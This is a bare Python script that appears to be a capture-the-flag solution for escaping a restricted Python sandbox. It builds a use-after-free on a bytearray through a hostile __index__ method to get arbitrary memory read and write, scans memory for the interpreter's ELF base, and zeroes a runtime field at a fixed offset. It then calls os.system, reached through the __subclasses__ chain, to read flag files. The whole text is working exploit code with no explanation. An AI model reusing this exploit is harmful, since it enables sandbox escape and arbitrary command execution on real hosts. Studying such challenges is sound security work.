try:
    "{__getitem__.xx}".format_map(vars(dict))
except Exception as e:
    global g
    g = e.obj
gi = lambda o, k: g(dict(vars(o)), k)
baset = g(dict(vars(bytearray)), "__setitem__")
baget = g(dict(vars(bytearray)), "__getitem__")
ga = g(g(globals(), "__builtins__"), "getattr")
def rq(mem, addr):
    global baget
    b = []
    for i in range(8):
        b.append(baget(mem, addr + i))
    return int.from_bytes(bytes(b), "little")
def getptr(func):
    a, b = str(func).split("0x")
    a, b = b.split(">")
    return int(a, 16)
class B:
    def __index__(self):
        global memory, uaf
        del uaf[:]
        memory = bytearray()
        uaf.extend([0] * 56)
        return 1
uaf = bytearray(56)
baset(uaf, 23, B())
subcls = g(dict(vars(type)), "__subclasses__")(object)
wc, = [cls for cls in subcls if "wrap_close" in str(cls)]
glob = ga(gi(wc, "__init__"), "__globals__")
system = g(glob, "system")
mw = ga(system, "__init__")
mw_addr = getptr(mw)
sys_obj = rq(memory, mw_addr + 24)
tp = rq(memory, sys_obj + 8)
addr = tp & (~0xfff)
base = 0
for k in range(262144):
    v = rq(memory, addr)
    if (v & 0xffffffff) == 0x464c457f and ((v >> 32) & 0xff) == 2:
        base = addr
        break
    addr = addr - 0x1000
runtime = base + 0x5accc0
head = runtime + 0xbf8
for i in range(8):
    baset(memory, head + i, 0)
system("cat /flag* /srv/flag* 2>/dev/null")
